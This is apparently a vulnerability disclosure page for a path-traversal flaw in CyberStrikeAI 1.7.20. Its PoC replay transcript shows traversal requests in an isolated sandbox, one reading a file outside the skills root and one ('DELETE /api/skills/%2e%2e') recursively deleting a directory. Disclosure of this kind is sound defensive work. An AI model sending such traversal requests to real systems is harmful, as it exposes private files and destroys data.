# CyberStrikeAI 1.7.20 — Skills path traversal, arbitrary file read (CAN-2026-2045070)

**MITRE CAN:** CAN-2026-2045070
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

CyberStrikeAI 1.7.20 resolves skill file paths from user input without confining them to the skills directory: a path-traversal payload reads arbitrary files outside the intended root (CWE-22). Verified by replaying the PoC against a locally built instance (replay transcript and binary sha256 included). CVSS 3.1 8.8. The vendor repository migrated to AIPentest/CyberStrikeAI; no CVE was issued by the vendor and GHSA-xprv-42mg-qjwq remained in Triage without response for 7 weeks, so a CNA-LR ID was requested.

---

## PoC replay transcript

```
══════════ 步骤0: 环境检查 ══════════
binary : /Users/nicolas/AI/ai_security/AutoCVE/projects/cyberstrikeai-verify/source/cyberstrike-ai (self-built @470eb5e)
work   : /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091

══════════ 步骤1: 搭建隔离复测环境 ══════════
17:  port: 8091
389:  path: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091/data/conversations.db
413:  tools_dir: /Users/nicolas/AI/ai_security/AutoCVE/projects/cyberstrikeai-verify/source/tools
427:  port: 8081 # MCP 服务器端口
566:skills_dir: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091/sandbox/skills

══════════ 步骤2: 启动实例 :8091 ══════════
一次性 admin 密码已从启动日志提取（u7Nb***，仅本次运行有效）

══════════ 步骤3: 登录 ══════════
token: 5f77ff7d***

══════════ 步骤4: 对照——正常读取（应成功）══════════
{"content":"# demo skill\n","path":"SKILL.md"}
[PASS] 正常文件读取可用

══════════ 步骤5: 漏洞1——路径穿越任意文件读取 ══════════
{"content":"TOP_SECRET_CANARY_1791081989\n","path":"secret_poc.txt"}
[PASS] 读到 skills 根之外的小金丝雀: TOP_SECRET_CANARY_1791081989

══════════ 步骤6: 漏洞2——路径穿越递归删除 ══════════
攻击前 sandbox/: CANARY_DO_NOT_DELETE.txt secret_poc.txt skills 
DELETE /api/skills/%2e%2e -> {"affected_roles":null,"message":"skill已删除"}
[PASS] 删除接口返回成功
[PASS] sandbox/ 整目录（含金丝雀）已被递归删除

══════════ 步骤7: 服务端日志留档 ══════════
[GIN] 2026/10/04 - 10:46:30 | 200 |     207.833µs |       127.0.0.1 | GET      "/api/skills/demo-skill/file?path=SKILL.md"
[GIN] 2026/10/04 - 10:46:30 | 200 |     121.291µs |       127.0.0.1 | GET      "/api/skills/../file?path=secret_poc.txt"
{"level":"info","timestamp":"2026-10-04T10:46:30.578+0800","caller":"handler/skills.go:474","msg":"删除skill成功","skill":".."}
[GIN] 2026/10/04 - 10:46:30 | 200 |    1.044334ms |       127.0.0.1 | DELETE   "/api/skills/.."

══════════ 复测完成（4/4 门禁通过）══════════
工作目录: /var/folders/3d/0vs6rftx2_l3m2cd6h98_7_00000gn/T//csai_replay_8091 (server.log / config.yaml)
```

## Binary sha256

```
d9b919e04ce7fd962170de767532bd66600a1db61118e659c94b942e9646cef6
```
